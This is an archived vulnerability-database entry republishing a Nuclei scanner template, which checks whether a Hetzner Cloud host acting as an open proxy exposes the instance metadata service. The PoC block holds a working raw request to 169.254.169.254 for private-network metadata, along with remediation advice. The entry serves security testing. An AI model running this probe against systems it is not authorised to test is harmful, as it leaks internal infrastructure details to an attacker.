---
title: 'metadata-service-hetzner: Hetzner Cloud Metadata Service Check'
cve: ''
severity: 高危
type: ''
vendor: ''
product: metadata service hetzner
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-hetzner.yaml
biupoc_url: https://poc.biu.life/ti/y0xneYlGTQYBs06Zt4H7rYddOWhLo4RWAGCKrvG8Igv7ejW29RSZkcmsMSso6iQALop_6KjPjerTCv2pt4TTi5vT6ETFdsW0
references:
- https://docs.hetzner.cloud/reference/cloud#server-metadata
- https://github.com/siderolabs/talos/issues/11755
- https://samrat.me/til-looking-up-a-vms-private-ip-in-hetzner/
- https://gist.github.com/paulc/127434c3466e4d4e9676268108b4efb0
- https://github.com/syself/cluster-api-provider-hetzner/discussions/691
- https://docs.hetzner.com/cloud/api/
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
---

# metadata-service-hetzner: Hetzner Cloud Metadata Service Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/y0xneYlGTQYBs06Zt4H7rYddOWhLo4RWAGCKrvG8Igv7ejW29RSZkcmsMSso6iQALop_6KjPjerTCv2pt4TTi5vT6ETFdsW0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：metadata service hetzner
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Hetzner Cloud host is configured as a proxy which allows access to the instance metadata service. This could allow significant access to the host/infrastructure.

## PoC

```yaml
id: metadata-service-hetzner

# This attack abuses a misconfigured proxy that allows access to the metadata
# IP or a name which resolves to the IP. A standard proxy request is made to
# the proxy using the full metadata URL, which the proxy will fulfill to its
# own metadata service.
#
# The proxy may also be vulnerable to host/port enumeration on localhost or
# inside the private network.
info:
  name: Hetzner Cloud Metadata Service Check
  author: sullo
  severity: critical
  description: The Hetzner Cloud host is configured as a proxy which allows access to the instance metadata service. This could allow significant access to the host/infrastructure.
  remediation: Disable the proxy or restrict configuration to only allow access to approved hosts/ports. Upgrade to IMDSv2 if possible.
  reference:
    - https://docs.hetzner.cloud/#server-metadata
    - https://blog.projectdiscovery.io/abusing-reverse-proxies-metadata/
    - https://www.mcafee.com/blogs/enterprise/cloud-security/how-an-attacker-could-use-instance-metadata-to-breach-your-app-in-aws/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N
    cvss-score: 9.3
    cwe-id: CWE-441
  metadata:
    max-request: 2
  tags: exposure,config,hetzner,proxy,misconfig,metadata,vuln

http:
  - raw:
      - |+
        GET http://{{hostval}}/v1/metadata/private-networks HTTP/1.1
        Host: {{hostval}}

    payloads:
      hostval:
        - aws.oast.online
        - 169.254.169.254
    unsafe: true
    matchers:
      - type: word
        part: body
        words:
          - "alias_ips:"
          - "local-ipv4:"
          - "instance-id:"
        condition: or
# digest: 4a0a00473045022011830925be6de78c3efdce6756a622c57ac7f2cb16f2fc061a73f2961b043c34022100f5b30c7ad4c3dbd49ca504810cd5d3f8890bc94076903a8ec7b9db3f11eb4f9d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_metadata-service-hetzner-hetzner-cloud-metadata-service-check.yaml`](../../pocs/2025/2025_metadata-service-hetzner-hetzner-cloud-metadata-service-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-hetzner.yaml
- https://docs.hetzner.cloud/reference/cloud#server-metadata
- https://github.com/siderolabs/talos/issues/11755
- https://samrat.me/til-looking-up-a-vms-private-ip-in-hetzner/
- https://gist.github.com/paulc/127434c3466e4d4e9676268108b4efb0
- https://github.com/syself/cluster-api-provider-hetzner/discussions/691
- https://docs.hetzner.com/cloud/api/
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
